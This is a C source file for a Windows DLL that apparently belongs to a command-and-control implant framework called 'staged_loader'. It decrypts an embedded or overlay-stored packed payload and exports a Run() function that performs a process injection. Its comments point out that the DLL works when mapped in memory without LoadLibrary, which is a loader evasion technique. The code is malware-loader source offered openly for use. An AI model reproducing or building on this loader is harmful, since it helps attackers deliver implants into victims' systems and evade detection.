/*
 * staged_loader DLL host.
 *
 * Built as `dll`, this wraps the same packed stage in a DLL instead of an
 * executable. It exports:
 *
 *   int __cdecl Run(void)  run one foreground injection
 *
 * Any loader that can map a PE and call a named export can use it. Because
 * the packed artifacts live in a data section (stage_data.S) rather than in
 * RCDATA resources, the exports work even when the DLL is mapped in memory
 * instead of loaded with LoadLibrary.
 *
 * The stage is built with STAGED_LOADER_NO_SERVICE, so a bare Run() performs
 * one injection and never touches the service manager.
 */
#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#ifndef WINVER
#define WINVER 0x0601
#endif
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif
#include <windows.h>
#include <winsock2.h>

#include "api.h"
#include "bootstrap.h"
#include "stage_data.h"
#include "winapi.h"
#ifndef STAGED_PAYLOAD_EMBEDDED
#include "overlay_read.h"
#endif

static int run_stage(int argc, wchar_t **argv) {
  unsigned char *cipher = NULL;
  size_t cipher_len = 0;
  int ret;

#ifdef STAGED_PAYLOAD_EMBEDDED
  cipher = (unsigned char *)staged_loader_payload_start;
  cipher_len =
      (size_t)(staged_loader_payload_end - staged_loader_payload_start);
#else
  if (overlay_read_payload(&cipher, &cipher_len) != 0) {
    return 1;
  }
#endif
  ret = staged_loader_bootstrap(
      staged_loader_stage_start,
      (size_t)(staged_loader_stage_end - staged_loader_stage_start),
      staged_loader_stage_key_start,
      (size_t)(staged_loader_stage_key_end - staged_loader_stage_key_start),
      cipher, cipher_len, staged_loader_key_start,
      (size_t)(staged_loader_key_end - staged_loader_key_start), argc, argv);
#ifndef STAGED_PAYLOAD_EMBEDDED
  SecureZeroMemory(cipher, cipher_len);
  c2_win_free(cipher);
#endif
  return ret;
}

__declspec(dllexport) int __cdecl Run(void) {
  wchar_t *argv[] = {L""};
  if (c2_win_api_init() != 0 || wl_winapi_init() != 0)
    return 1;
  return run_stage(1, argv);
}
